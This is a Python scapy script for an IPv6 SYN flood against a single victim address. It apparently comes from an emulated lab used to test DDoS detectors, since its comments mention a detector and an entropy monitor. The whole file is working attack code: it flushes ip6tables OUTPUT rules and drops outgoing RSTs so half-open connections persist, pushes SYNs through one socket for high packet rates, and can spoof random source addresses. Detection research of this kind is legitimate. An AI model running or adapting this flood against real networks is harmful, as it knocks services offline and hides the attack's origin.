"""IPv6 SYN flood (scapy, L2) at one victim. Run per attacker host.
  python3 attack.py <victim_ipv6> [duration] [--rate pps] [--count n]
Victim MAC derived from the last hextet of its IPv6. Fixed src port (edge sprays
anyway). Drops kernel RSTs so the half-open flood is not cancelled.
"""
import re, sys, time, random, argparse, subprocess
from scapy.all import Ether, IPv6, TCP, conf
import logging; logging.getLogger("scapy.runtime").setLevel(logging.ERROR)

ap = argparse.ArgumentParser()
ap.add_argument('victim', nargs='?', default='2001:1:1::4')
ap.add_argument('duration', nargs='?', type=float, default=3.0)
ap.add_argument('--rate', type=float, default=0.0)      # 0 = flood
ap.add_argument('--count', type=int, default=0)         # 0 = unlimited (within duration)
ap.add_argument('--spoof', action='store_true')         # randomize source IPv6 per packet
a = ap.parse_args()
vmac = f"aa:00:00:00:00:{int(a.victim.split(':')[-1], 16):02x}"

subprocess.run(['sysctl', '-w', 'net.ipv6.conf.all.disable_ipv6=0'], capture_output=True)
subprocess.run(['ip6tables', '-F', 'OUTPUT'], capture_output=True)
subprocess.run(['ip6tables', '-A', 'OUTPUT', '-p', 'tcp', '--tcp-flags', 'RST', 'RST', '-j', 'DROP'],
               capture_output=True)

link = subprocess.run(['ip', 'link'], capture_output=True, text=True).stdout
iface = next((m.group(1) for l in link.split('\n') if (m := re.search(r'\d+:\s+(h\d+-eth\d+)', l))), None)
mac = re.search(r'link/ether ([0-9a-f:]+)',
                subprocess.run(['ip', 'link', 'show', iface], capture_output=True, text=True).stdout).group(1)
a6 = subprocess.run(['ip', '-6', 'addr', 'show', iface], capture_output=True, text=True).stdout
src = (re.search(r'inet6 (2001[0-9a-f:]+)/', a6) or [None, '2001:1:1::1'])[1]

inter = 0.0 if a.rate <= 0 else 1.0 / a.rate
# [HARNESS] ONE socket for the whole run. The old per-packet sendp() opened a new socket
# for every SYN (~36 ms each = 28 pkt/s alone, ~4 pkt/s with 24 attackers in parallel),
# so "floods" never reached 2 x 48 SYNs on a detector. Measured: one socket = ~1250 pkt/s.
sock = conf.L2socket(iface=iface)
n, t0 = 0, time.time()
while time.time() - t0 < a.duration and not (a.count and n >= a.count):
    # spoof: random source IPv6 per packet (avoids ::1..::20 so it never collides
    # with a real host) -> explodes distinct-source count for the entropy monitor.
    s6 = f"2001:1:1::{random.randint(1, 0xffff):x}:{random.randint(0, 0xffff):x}" if a.spoof else src
    sock.send(Ether(src=mac, dst=vmac) / IPv6(src=s6, dst=a.victim) /
              TCP(sport=20000, dport=80, flags="S", seq=1000 + n))
    n += 1
    if inter:
        s = t0 + n * inter - time.time()
        if s > 0: time.sleep(s)
sock.close()
dt = time.time() - t0
print(f"[attack] {'spoofed ' if a.spoof else ''}{src} -> {a.victim}: {n} SYNs in {dt:.1f}s "
      f"({n / max(dt, 1e-3):.0f} pkt/s)")
